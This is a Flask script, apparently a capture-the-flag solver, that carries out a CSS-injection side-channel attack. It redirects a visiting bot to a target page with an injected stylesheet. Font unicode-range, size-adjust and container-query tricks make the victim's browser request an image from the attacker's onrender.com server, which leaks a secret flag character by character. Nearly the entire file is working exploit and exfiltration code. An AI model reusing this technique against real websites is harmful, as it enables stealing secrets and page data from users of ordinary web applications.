from flask import Flask, request, redirect
import urllib.parse
import sys
import os

app = Flask(__name__)

# ==========================================
MY_URL = "https://ctflagr.onrender.com"
TARGET_URL = "http://web:3000"
KNOWN_FLAG = "tkbctf{"
# ==========================================

@app.route('/s')
def start():
    global KNOWN_FLAG
    # URLからテストしたい文字を受け取る（デフォルトは 'a'）
    char = request.args.get('c', 'a')
    current_pos = len(KNOWN_FLAG)
    
    print(f"[*] Testing char: '{char}' at position {current_pos+1}", file=sys.stderr)
    
    hex_code = hex(ord(char))[2:].upper()
    safe_char = urllib.parse.quote(char)
    width_px = (current_pos + 1) * 24 
    
    css = f"""
    @font-face {{ font-family: 'probe'; src: local('monospace'); unicode-range: U+{hex_code}; size-adjust: 10000%; }}
    html {{ container-type: inline-size; height: 100vh; overflow-y: auto; overflow-x: hidden; }}
    body::before {{ content: var(--flag); display: block; font-family: monospace; font-size: 20px; white-space: pre-wrap; word-break: normal; width: {width_px}px; }}
    body::first-line {{ font-family: 'probe', monospace; }}
    @container (max-width: 800px) {{ body {{ background-image: url({MY_URL}/l?c={safe_char}&p={current_pos}) !important; }} }}
    """
    
    css = css.replace('\n', '').replace('  ', '')
    target_url = f"{TARGET_URL}/?sep=%20&css={urllib.parse.quote(css)}"
    
    # Botのトップレベル遷移を利用して強制的にターゲットへ飛ばす
    return f"<script>window.location.href = '{target_url}';</script>"

@app.route('/l')
def leak():
    global KNOWN_FLAG
    char = request.args.get('c')
    pos = request.args.get('p', type=int)

    if char in "tkbcf{" and pos == len(KNOWN_FLAG):
        return b'GIF...', 200, {'Content-Type': 'image/gif'}

    if char and pos == len(KNOWN_FLAG):
        KNOWN_FLAG += char
        print(f"[+] BOOM! Leaked: {KNOWN_FLAG}", file=sys.stderr)

    return b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;', 200, {'Content-Type': 'image/gif'}

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)